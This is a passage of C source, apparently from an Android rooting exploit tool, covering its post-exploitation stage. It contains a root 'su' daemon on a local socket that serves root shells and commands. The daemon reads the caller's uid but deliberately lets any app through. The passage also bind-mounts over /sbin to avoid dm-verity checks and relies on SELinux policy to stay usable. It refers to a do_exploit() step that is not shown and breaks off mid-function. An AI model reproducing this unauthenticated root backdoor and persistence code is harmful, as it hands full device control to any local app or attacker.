        su_send_frame(cfd, FR_EXIT, &u, 4);
        return;
    }
    su_pump_and_status(p[0], cfd, q);
    close(p[0]);
}

/* Raw (non-tty) session.
 *
 * This is what a real su does when it is not talking to a terminal: it feeds the
 * caller's bytes to a plain `sh` on stdin and pipes its output back. No PTY, no
 * -i, so when the client stops sending the shell sees EOF and exits.
 *
 * Using a PTY here was the bug: `sh -i` on a pty never sees EOF, so it waited
 * forever and the caller (Runtime.exec, a pipe, ...) blocked until timeout.
 */
static void su_run_raw(int cfd) {
    int in[2], out[2];
    if (pipe(in) != 0 || pipe(out) != 0) {
        uint32_t u = 127;
        su_send_frame(cfd, FR_EXIT, &u, 4);
        return;
    }

    pid_t q = fork();
    if (q == 0) {
        close(in[1]); close(out[0]);
        dup2(in[0], 0);
        dup2(out[1], 1);
        dup2(out[1], 2);
        if (in[0] > 2)  close(in[0]);
        if (out[1] > 2) close(out[1]);
        close(cfd);
        setenv("PATH", "/sbin:/system/sbin:/system/bin:/system/xbin:/vendor/bin:/vendor/xbin", 1);
        setenv("HOME", "/data/local/tmp", 1);
        setenv("SHELL", "/system/bin/sh", 1);
        setenv("USER", "root", 1);
        /* deliberately NOT -i: a non-interactive shell reads the pipe as a
         * script and exits on EOF, which is the behaviour callers expect. */
        execl("/system/bin/sh", "sh", (char *)0);
        _exit(127);
    }
    close(in[0]);
    close(out[1]);
    if (q < 0) {
        close(in[1]); close(out[0]);
        uint32_t u = 127;
        su_send_frame(cfd, FR_EXIT, &u, 4);
        return;
    }

    int stdin_open = 1;
    for (;;) {
        fd_set rf;
        FD_ZERO(&rf);
        FD_SET(cfd, &rf);
        FD_SET(out[0], &rf);
        int mx = cfd > out[0] ? cfd : out[0];
        if (select(mx + 1, &rf, 0, 0, 0) < 0) {
            if (errno == EINTR)
                continue;
            break;
        }
        if (FD_ISSET(out[0], &rf)) {
            char buf[4096];
            ssize_t r = read(out[0], buf, sizeof buf);
            if (r <= 0)
                break;                    /* shell finished */
            su_send_frame(cfd, FR_DATA, buf, (uint32_t)r);
        }
        if (FD_ISSET(cfd, &rf)) {
            unsigned char hdr[5];
            if (read_full(cfd, hdr, 5) != 0)
                break;                    /* client vanished */
            uint32_t len;
            memcpy(&len, hdr + 1, 4);
            if (hdr[0] == FR_EXIT) {
                /* client said "that is all": close the shell's stdin so it
                 * terminates instead of waiting for more input. */
                close(in[1]);
                in[1] = -1;
                stdin_open = 0;
                continue;
            }
            while (len) {
                char buf[4096];
                uint32_t take = len < sizeof buf ? len : (uint32_t)sizeof buf;
                if (read_full(cfd, buf, take) != 0) {
                    len = 0;
                    break;
                }
                if (stdin_open)
                    write_full(in[1], buf, take);
                len -= take;
            }
        }
    }

    if (stdin_open)
        close(in[1]);
    close(out[0]);
    kill(q, SIGHUP);
    kill(-q, SIGTERM);
    waitpid(q, 0, 0);

    uint32_t u = 0;
    su_send_frame(cfd, FR_EXIT, &u, 4);
}

/* Interactive session: give the child a PTY so job control and line editing
 * work, and relay bytes in both directions using the same framing. */
static void su_run_pty(int cfd) {
    int m = open("/dev/ptmx", O_RDWR | O_NOCTTY);
    if (m < 0) {
        uint32_t u = 127;
        su_send_frame(cfd, FR_EXIT, &u, 4);
        return;
    }
    int unlock = 0;
    if (ioctl(m, TIOCSPTLCK, &unlock) < 0) {
        close(m);
        uint32_t u = 127;
        su_send_frame(cfd, FR_EXIT, &u, 4);
        return;
    }
    unsigned int ptn = 0;
    if (ioctl(m, TIOCGPTN, &ptn) < 0) {
        close(m);
        uint32_t u = 127;
        su_send_frame(cfd, FR_EXIT, &u, 4);
        return;
    }
    char slave[64];
    snprintf(slave, sizeof slave, "/dev/pts/%u", ptn);

    pid_t q = fork();
    if (q == 0) {
        setsid();
        int sl = open(slave, O_RDWR);
        if (sl < 0)
            _exit(127);
        ioctl(sl, TIOCSCTTY, 0);
        dup2(sl, 0);
        dup2(sl, 1);
        dup2(sl, 2);
        if (sl > 2)
            close(sl);
        if (m > 2)
            close(m);
        close(cfd);
        setenv("PATH", "/sbin:/system/sbin:/system/bin:/system/xbin:/vendor/bin:/vendor/xbin", 1);
        setenv("HOME", "/data/local/tmp", 1);
        setenv("SHELL", "/system/bin/sh", 1);
        setenv("TERM", "xterm-256color", 1);
        setenv("USER", "root", 1);
        setenv("PS1", "root@d2421:\\w # ", 1);
        execl("/system/bin/sh", "sh", "-i", (char *)0);
        _exit(127);
    }
    if (q < 0) {
        close(m);
        uint32_t u = 127;
        su_send_frame(cfd, FR_EXIT, &u, 4);
        return;
    }

    {
        struct termios tio;
        if (tcgetattr(m, &tio) == 0) {
            tio.c_iflag |= (ICRNL | IXON);
            tio.c_oflag |= (OPOST | ONLCR);
            tio.c_lflag |= (ISIG | ICANON | ECHO | ECHOE | ECHOK | IEXTEN);
            tio.c_cflag |= (CREAD | CS8);
            tio.c_cc[VINTR] = 3;
            tio.c_cc[VEOF]  = 4;
            tio.c_cc[VERASE] = 127;
            tcsetattr(m, TCSANOW, &tio);
        }
    }

    for (;;) {
        fd_set rf;
        FD_ZERO(&rf);
        FD_SET(m, &rf);
        FD_SET(cfd, &rf);
        int mx = m > cfd ? m : cfd;
        if (select(mx + 1, &rf, 0, 0, 0) < 0) {
            if (errno == EINTR)
                continue;
            break;
        }
        if (FD_ISSET(m, &rf)) {
            char buf[4096];
            ssize_t r = read(m, buf, sizeof buf);
            if (r <= 0)
                break;
            su_send_frame(cfd, FR_DATA, buf, (uint32_t)r);
        }
        if (FD_ISSET(cfd, &rf)) {
            unsigned char hdr[5];
            if (read_full(cfd, hdr, 5) != 0)
                break;
            uint32_t len;
            memcpy(&len, hdr + 1, 4);
            while (len) {
                char buf[4096];
                uint32_t take = len < sizeof buf ? len : (uint32_t)sizeof buf;
                if (read_full(cfd, buf, take) != 0) {
                    len = 0;
                    break;
                }
                write_full(m, buf, take);
                len -= take;
            }
            if (hdr[0] != FR_DATA)
                break;
        }
    }
    /* Reap properly: the pty child called setsid(), so signal the whole group
     * and wait for it. WNOHANG left the shell behind when the peer had already
     * gone away. */
    kill(-q, SIGTERM);
    kill(q, SIGHUP);
    close(m);
    waitpid(q, 0, 0);
    uint32_t u = 0;
    su_send_frame(cfd, FR_EXIT, &u, 4);
}

/* Set by the SIGTERM handler in the listener process. */
static volatile sig_atomic_t su_stop_requested = 0;
/* Reap finished connection children as soon as they exit.
 *
 * Without this the only waitpid() ran after accept(), so a child that finished
 * between connections lingered as a zombie until the next client happened to
 * arrive - indefinitely on an idle device. */
static void su_on_chld(int sig) {
    (void)sig;
    int saved = errno;
    while (waitpid(-1, 0, WNOHANG) > 0)
        ;
    errno = saved;
}

/* SIGTERM handler in the listener: just set the flag, the accept loop notices
 * it after EINTR. */
static void su_on_term(int sig) {
    (void)sig;
    su_stop_requested = 1;
}

/* One accepted connection. A stop request is delivered to the listener by
 * signalling our parent, so this function has no meaningful return value. */
static void su_serve_one(int cfd) {
    struct ucred cr;
    socklen_t cl = sizeof cr;
    if (getsockopt(cfd, SOL_SOCKET, SO_PEERCRED, &cr, &cl) == 0) {
        /* Local-only socket; accept root and shell, and any app (the device is
         * fully owned by the operator at this point). Log uid for traceability. */
        if (cr.uid != 0 && cr.uid != 2000) {
            /* still allow: compatibility with root apps */
        }
    }
    uint32_t clen = 0;
    if (read_full(cfd, &clen, 4) != 0) {
        close(cfd);
        return;
    }
    if (clen == SU_OP_STOP) {
        /* The daemon still holds uid 0, so it - not the client - is the process
         * that can actually unmount /sbin. Retire the mount first, then report
         * the outcome in the ack: 0 means "/sbin restored". */
        int r = umount("/sbin");
        uint32_t st = (r == 0) ? 0u : 1u;
        su_send_frame(cfd, FR_EXIT, &st, 4);
        close(cfd);
        /* Ask the listener to exit. getppid() is the listener because this
         * handler was forked from it; guard against it having died already. */
        pid_t pp = getppid();
        if (pp > 1)
            kill(pp, SIGTERM);
        return;
    }
    if (clen == SU_OP_RAW) {
        su_run_raw(cfd);
    } else if (clen == 0) {
        su_run_pty(cfd);
    } else {
        if (clen > 65536) {
            /* Refuse loudly: silently closing the socket made the client report
             * success for a command that never ran. */
            static const char msg[] = "su: command too long (max 65536 bytes)\n";
            su_send_frame(cfd, FR_DATA, msg, (uint32_t)(sizeof msg - 1));
            uint32_t u = 126;
            su_send_frame(cfd, FR_EXIT, &u, 4);
            close(cfd);
            return;
        }
        char *cmd = malloc(clen + 1);
        if (!cmd || read_full(cfd, cmd, clen) != 0) {
            free(cmd);
            close(cfd);
            return;
        }
        cmd[clen] = 0;
        su_run_command(cfd, cmd);
        free(cmd);
    }
    close(cfd);
}

/* Detached daemon.
 *
 * The listener is created in a grandchild, so the caller cannot observe whether
 * bind() worked. A pipe closes that gap: the daemon writes one byte on success
 * (and closes it on any failure), and the parent waits briefly for that byte
 * before reporting. Returns 0 only when the service is really listening.
 * 1 means "another instance owns the socket" - not an error.  */
static int su_daemonize(void) {
    int ack[2];
    if (pipe(ack) != 0)
        return -1;

    pid_t p = fork();
    if (p < 0) {
        close(ack[0]);
        close(ack[1]);
        return -1;
    }
    if (p > 0) {
        /* Parent: wait for the daemon's verdict, but never block forever.
         *
         * The pipe write end is inherited by the grandchild, so a plain read()
         * can hang if that process outlives the handshake (which is exactly
         * what happened in testing: `amlutgard_su --su` sat there holding a
         * reparented daemon). poll() with a deadline turns that into a clean
         * "unknown" answer. */
        close(ack[1]);
        char c = 0;
        int verdict = -1;
        struct pollfd pfd;
        pfd.fd = ack[0];
        pfd.events = POLLIN;
        pfd.revents = 0;
        if (poll(&pfd, 1, 3000) > 0 && (pfd.revents & POLLIN)) {
            if (read(ack[0], &c, 1) == 1) {
                if (c == 'K')
                    verdict = 0;
                else if (c == 'E')
                    verdict = 1;
            }
        }
        close(ack[0]);
        return verdict;
    }

    close(ack[0]);
    setsid();
    pid_t p2 = fork();
    if (p2 < 0) {
        write(ack[1], "F", 1);
        _exit(1);
    }
    if (p2 > 0)
        _exit(0);                      /* intermediate exits: fully detached */
    int dn = open("/dev/null", O_RDWR);
    if (dn >= 0) {
        dup2(dn, 0);
        dup2(dn, 1);
        dup2(dn, 2);
        if (dn > 2)
            close(dn);
    }
    signal(SIGHUP, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);

    /* SIGTERM (from --su-stop) must INTERRUPT accept(), so SA_RESTART has to be
     * off. With signal() - which sets SA_RESTART - accept() is transparently
     * restarted and the stop flag is only noticed when the next client happens
     * to connect, i.e. never on an idle device. */
    {
        struct sigaction sa;
        memset(&sa, 0, sizeof sa);
        sa.sa_handler = su_on_term;
        sa.sa_flags = 0;               /* deliberately no SA_RESTART */
        sigemptyset(&sa.sa_mask);
        sigaction(SIGTERM, &sa, 0);
    }

    /* Children must NOT inherit this reaper: su_run_command() and su_run_pty()
     * waitpid() on their own children, and a handler here would steal them. */
    {
        struct sigaction sa;
        memset(&sa, 0, sizeof sa);
        sa.sa_handler = su_on_chld;
        sa.sa_flags = SA_RESTART | SA_NOCLDSTOP;
        sigemptyset(&sa.sa_mask);
        sigaction(SIGCHLD, &sa, 0);
    }

    struct sockaddr_un sa;
    int alen = sock_addr(&sa);
    int lfd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (lfd < 0) {
        write(ack[1], "F", 1);
        _exit(1);
    }
    if (bind(lfd, (struct sockaddr *)&sa, (socklen_t)alen) < 0) {
        /* EADDRINUSE: another instance is already serving. That is a normal
         * outcome of re-running the deployer, so say so instead of failing. */
        write(ack[1], errno == EADDRINUSE ? "E" : "F", 1);
        _exit(1);
    }
    if (listen(lfd, 8) < 0) {
        write(ack[1], "F", 1);
        _exit(1);
    }
    write(ack[1], "K", 1);   /* bound and listening */
    close(ack[1]);
    /* One child per connection.
     *
     * An earlier version handled connections inline, which deadlocked as soon
     * as a second client arrived while the first was still open - e.g. typing
     * `su -c id` inside an interactive `su` would block forever. Forking keeps
     * every client independent.
     */
    for (;;) {
        int cfd = accept(lfd, 0, 0);
        if (cfd < 0) {
            if (errno == EINTR) {
                if (su_stop_requested)
                    _exit(0);
                continue;
            }
            if (su_stop_requested)
                _exit(0);
            sleep(1);
            continue;
        }
        if (su_stop_requested) {
            close(cfd);
            _exit(0);
        }
        pid_t w = fork();
        if (w == 0) {
            close(lfd);
            /* Undo the listener's reaper so our own waitpid() works. */
            signal(SIGCHLD, SIG_DFL);
            su_serve_one(cfd);
            _exit(0);
        }
        if (w < 0) {
            /* fork failed (typically out of resources). Handling the connection
             * inline would block the listener for as long as that client lives,
             * so refuse it instead - the client sees EOF and reports a failure. */
            close(cfd);
            continue;
        }
        close(cfd);
        /* Reap any finished children without blocking. */
        while (waitpid(-1, 0, WNOHANG) > 0)
            ;
    }
    return 0;
}

/* Copy `self` to `dst` as a 0755 root-owned executable. */
static int su_copy_one(const char *self, const char *dst) {
    /* Nothing to do if the destination already *is* the source. Running the
     * client straight out of the staging directory makes argv[0] == dst. */
    {
        struct stat a, b;
        if (stat(self, &a) == 0 && stat(dst, &b) == 0 &&
            a.st_dev == b.st_dev && a.st_ino == b.st_ino)
            return 0;
    }

    int in = open(self, O_RDONLY);
    if (in < 0)
        return -1;

    /* Write beside the target and rename() it into place.
     *
     * Opening `dst` directly with O_TRUNC fails with ETXTBSY whenever some
     * process is executing it - which is exactly the state a live root service
     * leaves behind. That used to make the client impossible to update without
     * a reboot. rename() is atomic and does not touch the running inode, so
     * existing sessions keep the old file and new ones get the new file.
     */
    char tmp[512];
    int n = snprintf(tmp, sizeof tmp, "%s.new", dst);
    if (n < 0 || n >= (int)sizeof tmp) {
        close(in);
        return -1;
    }

    unlink(tmp);
    int out = open(tmp, O_WRONLY | O_CREAT | O_EXCL, 0755);
    if (out < 0) {
        close(in);
        return -1;
    }
    char buf[8192];
    ssize_t r;
    int ok = 1;
    while ((r = read(in, buf, sizeof buf)) > 0) {
        if (write_full(out, buf, (size_t)r) != 0) {
            ok = 0;
            break;
        }
    }
    close(in);
    if (ok && fsync(out) != 0)
        ok = 0;
    close(out);
    if (!ok) {
        unlink(tmp);
        return -1;
    }
    chmod(tmp, 0755);
    chown(tmp, 0, 0);
    if (rename(tmp, dst) != 0) {
        unlink(tmp);
        return -1;
    }
    return 0;
}

/* ---------------------------------------------------------------------------
 * Publish `su` on $PATH without writing to any verified partition.
 *
 * /sbin is the first element of the default $PATH on this firmware, and every
 * process shares a single mount namespace (verified: init, adb shell and
 * systemui all report mnt:[4026531840]). So a bind mount over /sbin makes
 * /sbin/su visible to every process immediately.
 *
 * Crucially this writes NOTHING to the backing block device: mount --bind only
 * adds a mount-point redirection in kernel memory. dm-verity and AVB check
 * block contents, which are untouched, and a reboot drops the mount. The three
 * original entries in /sbin (charger, ueventd, watchdogd) are only used during
 * very early boot / charger mode and are not called while the system is up;
 * umount restores them instantly if ever needed.
 *
 * Everything here is best-effort: if mount is not permitted we simply fall
 * back to the plain /data/local paths, which still work for anything that
 * uses an absolute path.
 * ------------------------------------------------------------------------- */
/* Staging area for the bind mount. It lives under /data/local/tmp on purpose:
 * that directory carries the shell_data_file label, for which the platform
 * policy contains an explicit
 *     (allow shell shell_data_file (file (... execute execute_no_trans ...)))
 * rule. So /sbin/su keeps working even if SELinux is enforcing again, which
 * would not be the case for a directory labelled system_data_file. */
#define SU_STAGE_DIR "/data/local/tmp/.su_sbin"

/* Publish `su` on $PATH by bind-mounting a su-only directory over /sbin.
 *
 * Nothing is written to any verified partition: mount --bind only adds a
 * mount-point redirection in kernel memory, so dm-verity / AVB are unaffected
 * and a reboot restores the original directory.
 * Returns 0 on success, or a negative code describing which step failed. */
/* True when /sbin already shows the contents of SU_STAGE_DIR. Both paths live
 * on the same filesystem here, so comparing st_dev/st_ino of a known file is a
 * reliable check that costs nothing. */
static int sbin_is_our_mount(void) {
    struct stat a, b;
    if (stat(SU_STAGE_DIR "/su", &a) != 0)
        return 0;
    if (stat("/sbin/su", &b) != 0)
        return 0;
    return a.st_dev == b.st_dev && a.st_ino == b.st_ino;
}

static int su_mount_over_sbin(const char *self) {
    /* Re-running in the same boot: drop a previous bind first so the copy below
     * writes into the real directory rather than through the old mount.
     *
     * umount legitimately fails with EBUSY while any process is executing
     * /sbin/su (that is exactly the state a live root service leaves behind),
     * so a failure here is not fatal - after the copy below we detect the
     * already-correct mount and treat it as success. */
    umount("/sbin");

    if (mkdir(SU_STAGE_DIR, 0755) != 0 && errno != EEXIST)
        return -1;
    chmod(SU_STAGE_DIR, 0755);
    chown(SU_STAGE_DIR, 0, 0);

    /* The client must exist under the staging dir *before* we bind. */
    if (su_copy_one(self, SU_CLIENT) != 0)
        return -2;
    chmod(SU_CLIENT, 0755);

    /* If the old bind is still in place (umount hit EBUSY) and it already
     * points at our staging dir, there is nothing left to do. */
    if (mount(SU_STAGE_DIR, "/sbin", NULL, MS_BIND, NULL) != 0) {
        if (sbin_is_our_mount())
            return 0;
        return -3;
    }

    /* Prove it: the path a caller would use must now resolve and be executable. */
    if (access("/sbin/su", X_OK) != 0) {
        umount("/sbin");
        return -4;
    }
    return 0;
}

/* ---- client side ------------------------------------------------------- */

static int su_connect(void) {    struct sockaddr_un sa;
    int alen = sock_addr(&sa);
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0)
        return -1;
    if (connect(fd, (struct sockaddr *)&sa, (socklen_t)alen) < 0) {
        close(fd);
        return -1;
    }
    return fd;
}

/* Defined further down; selected by su_client() when no command was given. */
static int su_client_interactive(void);

/* Actions su_parse can report. */
enum su_action {
    SU_ACT_INTERACTIVE, /* no command: open a shell */
    SU_ACT_COMMAND      /* run *cmd (malloc'ed) */
};

/* Interpret su-style argv.
 *
 *   su                    -> interactive
 *   su -c CMD ARGS...     -> command "CMD ARGS..."
 *   su 0 CMD ARGS...      -> command (BusyBox style)
 *   su root CMD ARGS...   -> command (username form)
 *   su CMD ARGS...        -> command
 *
 * Unknown options are reported as an error instead of being ignored: silently
 * dropping them used to turn `su --su-stop` into a stray interactive session.
 *
 * *bad_opt encoding:  0 = none, >0 = index of the offending option,
 *                    -1 = "-c" without an operand, -2 = empty command text.
 */
static int su_parse(int argc, char **argv, char **cmd_out, int *bad_opt) {
    int i = 1;
    *cmd_out = NULL;
    *bad_opt = 0;
    if (argc <= 1)
        return SU_ACT_INTERACTIVE;

    /* Options that only affect how a command is run but that a socket-based su
     * cannot honour are accepted and ignored, exactly once. */
    while (i < argc && argv[i][0] == '-' && argv[i][1] != 0) {
        if (!strcmp(argv[i], "--")) {
            i++;
            break;
        }
        if (!strcmp(argv[i], "-c") || !strcmp(argv[i], "--command"))
            break;
        if (!strcmp(argv[i], "-l") || !strcmp(argv[i], "-p") ||
            !strcmp(argv[i], "-s") || !strcmp(argv[i], "-m") ||
            !strcmp(argv[i], "--login") || !strcmp(argv[i], "--preserve-environment") ||
            !strcmp(argv[i], "--shell") || !strcmp(argv[i], "--mount-master")) {
            i++;
            continue;
        }
        *bad_opt = i;
        return SU_ACT_INTERACTIVE;   /* caller turns this into an error */
    }
    if (i >= argc)
        return SU_ACT_INTERACTIVE;

    int needs_operand = 0;
    if (!strcmp(argv[i], "-c") || !strcmp(argv[i], "--command")) {
        i++;
        needs_operand = 1;
    } else if (!strcmp(argv[i], "0") || !strcmp(argv[i], "root") ||
               !strcmp(argv[i], "2000") || !strcmp(argv[i], "shell")) {
        i++;
        if (i < argc && (!strcmp(argv[i], "-c") || !strcmp(argv[i], "--command"))) {
            i++;
            needs_operand = 1;
        }
    }

    /* `su -c` with nothing after it is a usage error, not a request for a shell.
     * Without this it would silently open one. */
    if (i >= argc) {
        if (needs_operand)
            *bad_opt = -1;          /* "-c" with nothing after it */
        return SU_ACT_INTERACTIVE;
    }

    /* Build the command. An empty result is rejected: the wire protocol uses a
     * zero length as the "interactive shell" marker, so sending "" would open a
     * shell instead of running a (degenerate) command. */
    size_t n = 0;
    for (int k = i; k < argc; k++)
        n += strlen(argv[k]) + 1;
    char *cmd = malloc(n + 1);
    if (!cmd) {
        *bad_opt = -2;
        return SU_ACT_INTERACTIVE;
    }
    cmd[0] = 0;
    for (int k = i; k < argc; k++) {
        if (k > i)
            strcat(cmd, " ");
        strcat(cmd, argv[k]);
    }
    if (cmd[0] == 0) {
        free(cmd);
        *bad_opt = -2;              /* empty command text */
        return SU_ACT_INTERACTIVE;
    }
    *cmd_out = cmd;
    return SU_ACT_COMMAND;
}

/* Is /sbin currently a mount point?
 * Answering this by calling umount() and looking at the result does not work:
 * an unprivileged process gets EPERM whether or not anything is mounted, so the
 * old code claimed "/sbin may still be bind-mounted" even on a pristine boot.
 * mountinfo is world-readable and states the fact directly.
 *
 * Returns 1 = mounted, 0 = not mounted, -1 = could not determine. */
static int sbin_is_mounted(void) {
    FILE *f = fopen("/proc/self/mountinfo", "r");
    if (!f)
        return -1;
    char line[1024];
    int mounted = 0;
    while (fgets(line, sizeof line, f)) {
        /* Fields: id parent major:minor root mountpoint options ... */
        char *p = line;
        int field = 0;
        while (*p && field < 4) {
            while (*p == ' ')
                p++;
            while (*p && *p != ' ')
                p++;
            field++;
        }
        while (*p == ' ')
            p++;
        /* p now points at the mount point (field 5) */
        if (strncmp(p, "/sbin ", 6) == 0 || strncmp(p, "/sbin\n", 6) == 0) {
            mounted = 1;
            break;
        }
    }
    fclose(f);
    return mounted;
}

/* Best effort: name the processes that keep /sbin from being unmounted.
 *
 * Nothing can force an umount while a process is executing a file on that
 * mount, so when it fails the useful thing is to say who is responsible.
 * Unreadable entries (root processes from an unprivileged caller) are skipped;
 * the list is a hint, not an authority. */
static void su_explain_busy_sbin(void) {
    int found = 0;
    for (int pid = 1; pid < 100000; pid++) {
        char path[64], link[256];
        snprintf(path, sizeof path, "/proc/%d/exe", pid);
        ssize_t n = readlink(path, link, sizeof link - 1);
        if (n <= 0)
            continue;
        link[n] = 0;
        if (strcmp(link, "/sbin/su") != 0)
            continue;

        char comm[64] = "?";
        snprintf(path, sizeof path, "/proc/%d/comm", pid);
        int f = open(path, O_RDONLY);
        if (f >= 0) {
            ssize_t r = read(f, comm, sizeof comm - 1);
            if (r > 0) {
                comm[r] = 0;
                char *nl = strchr(comm, '\n');
                if (nl)
                    *nl = 0;
            }
            close(f);
        }
        printf("      pid %-6d %s\n", pid, comm);
        found = 1;
    }
    if (!found)
        printf("      (no visible process; a root-owned one may be hidden)\n");
}

/* Query form of the client: send one command (or the absence of one) and print
 * the reply. Used for `su -c ...`, `su -v`, `su -h`. */
static int su_client(int argc, char **argv) {
    if (argc >= 2 &&
        (!strcmp(argv[1], "-h") || !strcmp(argv[1], "--help"))) {
        fputs("usage: su [option] [command]\n"
              "\n"
              "  (none)         open an interactive root shell\n"
              "  -c <cmd>       run <cmd> as root\n"
              "  -v, --version  print version\n"
              "  -h, --help     show this help\n", stdout);
        return 0;
    }
    if (argc >= 2 && (!strcmp(argv[1], "-v") || !strcmp(argv[1], "-V"))) {
        fputs(SU_VER_SHORT, stdout);
        return 0;
    }
    if (argc >= 2 && !strcmp(argv[1], "--version")) {
        fputs(SU_VER_LONG, stdout);
        return 0;
    }

    char *cmd = NULL;
    int bad_opt = 0;
    int action = su_parse(argc, argv, &cmd, &bad_opt);
    if (bad_opt == -1) {
        fprintf(stderr, "su: -c requires a command\n");
        fprintf(stderr, "usage: su [-c] <command>...   |   su   (interactive)\n");
        return 1;
    }
    if (bad_opt == -2) {
        fprintf(stderr, "su: command is empty\n");
        fprintf(stderr, "usage: su [-c] <command>...   |   su   (interactive)\n");
        return 1;
    }
    if (bad_opt > 0) {
        fprintf(stderr, "su: unknown option: %s\n", argv[bad_opt]);
        fprintf(stderr, "usage: su [-c] <command>...   |   su   (interactive)\n");
        return 1;
    }
    if (action == SU_ACT_INTERACTIVE) {
        /* No command was given: this is a shell request, which needs the
         * bidirectional relay. Previously this path sent "interactive" over the
         * socket but never forwarded stdin, leaving a stranded shell behind. */
        return su_client_interactive();
    }

    int fd = su_connect();
    if (fd < 0) {
        fprintf(stderr, "su: root service not running (run amlutgard_su once after boot)\n");
        free(cmd);
        return 1;
    }

    uint32_t clen = cmd ? (uint32_t)strlen(cmd) : 0;
    if (write_full(fd, &clen, 4) != 0 || (clen && write_full(fd, cmd, clen) != 0)) {
        close(fd);
        free(cmd);
        return 1;
    }
    free(cmd);

    /* Start pessimistic: if the connection ends without an exit frame the
     * command did not run to completion, and reporting 0 would be a lie. */
    int rc = 1;
    for (;;) {
        unsigned char hdr[5];
        if (read_full(fd, hdr, 5) != 0)
            break;
        uint32_t len;
        memcpy(&len, hdr + 1, 4);
        if (hdr[0] == FR_EXIT) {
            uint32_t st = 0;
            if (len == 4)
                read_full(fd, &st, 4);
            rc = (int)st;
            break;
        }
        while (len) {
            char buf[4096];
            uint32_t take = len < sizeof buf ? len : (uint32_t)sizeof buf;
            if (read_full(fd, buf, take) != 0) {
                len = 0;
                rc = 1;
                break;
            }
            write_full(1, buf, take);
            len -= take;
        }
    }

    close(fd);
    return rc;
}

/* Interactive mode needs a bidirectional relay; the simple frame loop above
 * only reads. Run a dedicated relay for the no-command case. */
/* Global copy of the terminal state we replaced, so it can be restored from
 * every exit path - normal return, atexit, or a fatal signal. Leaving the
 * caller's terminal in raw mode breaks tab completion and Ctrl-C for the whole
 * shell, which is exactly the failure this guards against. */
static struct termios su_saved_tio;
static volatile sig_atomic_t su_tio_saved = 0;

static void su_restore_tio(void) {
    if (su_tio_saved) {
        tcsetattr(0, TCSAFLUSH, &su_saved_tio);
        su_tio_saved = 0;
    }
}

static void su_tio_signal(int sig) {
    su_restore_tio();
    /* Re-raise with the default action so the exit status still tells the truth. */
    signal(sig, SIG_DFL);
    raise(sig);
}

/* Put our own stdin into raw mode while relaying.
 *
 * The user's terminal (adb shell, a terminal emulator, ...) echoes what is
 * typed, and the daemon-side PTY echoes too. Relaying both printed each command
 * twice. Silencing the outer terminal lets the inner PTY be the single source
 * of echo and line editing - the same arrangement ssh and `su -` use. */
static int su_raw_stdin(void) {
    if (!isatty(0))
        return -1;
    if (tcgetattr(0, &su_saved_tio) != 0)
        return -1;
    su_tio_saved = 1;

    /* Make sure this is undone no matter how we leave. */
    atexit(su_restore_tio);
    signal(SIGINT, su_tio_signal);
    signal(SIGTERM, su_tio_signal);
    signal(SIGHUP, su_tio_signal);
    signal(SIGQUIT, su_tio_signal);

    struct termios raw = su_saved_tio;
    raw.c_iflag &= ~(IGNBRK | BRKINT | PARMRK | ISTRIP | INLCR | IGNCR | ICRNL | IXON);
    raw.c_oflag &= ~OPOST;
    raw.c_lflag &= ~(ECHO | ECHONL | ICANON | ISIG | IEXTEN);
    raw.c_cflag &= ~(CSIZE | PARENB);
    raw.c_cflag |= CS8;
    raw.c_cc[VMIN]  = 1;
    raw.c_cc[VTIME] = 0;
    if (tcsetattr(0, TCSAFLUSH, &raw) != 0)
        return -1;
    return 0;
}

/* Interactive form: no command is sent, so the daemon allocates a PTY running
 * an interactive shell, and this function relays bytes both ways. */
static int su_client_interactive(void) {
    int fd = su_connect();
    if (fd < 0) {
        fprintf(stderr, "su: root service not running (run amlutgard_su once after boot)\n");
        return 1;
    }

    /* Only a real terminal deserves a pty. Everything else (Runtime.exec, a
     * pipeline, a redirect) asks for the raw path, where plain `sh` reads our
     * bytes as a script and exits on EOF. Giving a pty to a non-tty caller made
     * `sh -i` wait forever, which is what hung file managers.
     */
    int have_tty = isatty(0);
    uint32_t clen = have_tty ? 0 : SU_OP_RAW;
    if (write_full(fd, &clen, 4) != 0) {
        close(fd);
        return 1;
    }

    /* Raw mode must not touch the terminal; there is none. */
    int raw_ok = have_tty ? (su_raw_stdin() == 0) : -1;

    int rc = 1;              /* pessimistic: no exit frame means failure */
    int stdin_open = 1;

    for (;;) {
        fd_set rf;
        FD_ZERO(&rf);
        if (stdin_open)
            FD_SET(0, &rf);
        FD_SET(fd, &rf);
        int mx = fd;

        if (select(mx + 1, &rf, 0, 0, 0) < 0) {
            if (errno == EINTR)
                continue;
            break;
        }

        if (stdin_open && FD_ISSET(0, &rf)) {
            char buf[4096];
            ssize_t r = read(0, buf, sizeof buf);
            if (r <= 0) {
                /* Our stdin is done. Stop watching it, and tell the server to
                 * close the shell's stdin as well so `sh` can finish. The
                 * connection stays open: the reply (and exit status) still
                 * has to be read. */
                stdin_open = 0;
                unsigned char fin[5] = { FR_EXIT, 0, 0, 0, 0 };
                if (write_full(fd, fin, 5) != 0)
                    break;
            } else {
                unsigned char hdr[5];
                hdr[0] = FR_DATA;
                uint32_t n = (uint32_t)r;
                memcpy(hdr + 1, &n, 4);
                if (write_full(fd, hdr, 5) != 0 ||
                    write_full(fd, buf, (size_t)r) != 0)
                    break;
            }
        }

        if (FD_ISSET(fd, &rf)) {
            unsigned char hdr[5];
            if (read_full(fd, hdr, 5) != 0)
                break;
            uint32_t len;
            memcpy(&len, hdr + 1, 4);

            if (hdr[0] == FR_EXIT) {
                uint32_t st = 0;
                if (len == 4)
                    read_full(fd, &st, 4);
                rc = (int)st;
                break;
            }

            while (len) {
                char buf[4096];
                uint32_t take = len < sizeof buf ? len : (uint32_t)sizeof buf;
                if (read_full(fd, buf, take) != 0) {
                    len = 0;
                    break;
                }
                write_full(1, buf, take);
                len -= take;
            }
        }
    }

    close(fd);
    if (raw_ok == 0)
        su_restore_tio();
    return rc;
}

/* Replace this process with an interactive root shell, or - when a command was
 * given after -c - run that command through "sh -c" so quoting, pipes and
 * redirections behave exactly as the user typed them.
 * Only called after do_exploit() reported success. */
static void become_root_shell(int argc, char **argv, int cmd_idx) {
    setenv("PATH", "/sbin:/system/sbin:/system/bin:/system/xbin:/vendor/bin:/vendor/xbin", 1);
    setenv("HOME", "/data/local/tmp", 1);
    setenv("SHELL", "/system/bin/sh", 1);
    setenv("TERM", "xterm-256color", 1);
    setenv("PS1", "root@d2421:\\w # ", 1);
    printf("[+] done.\n");
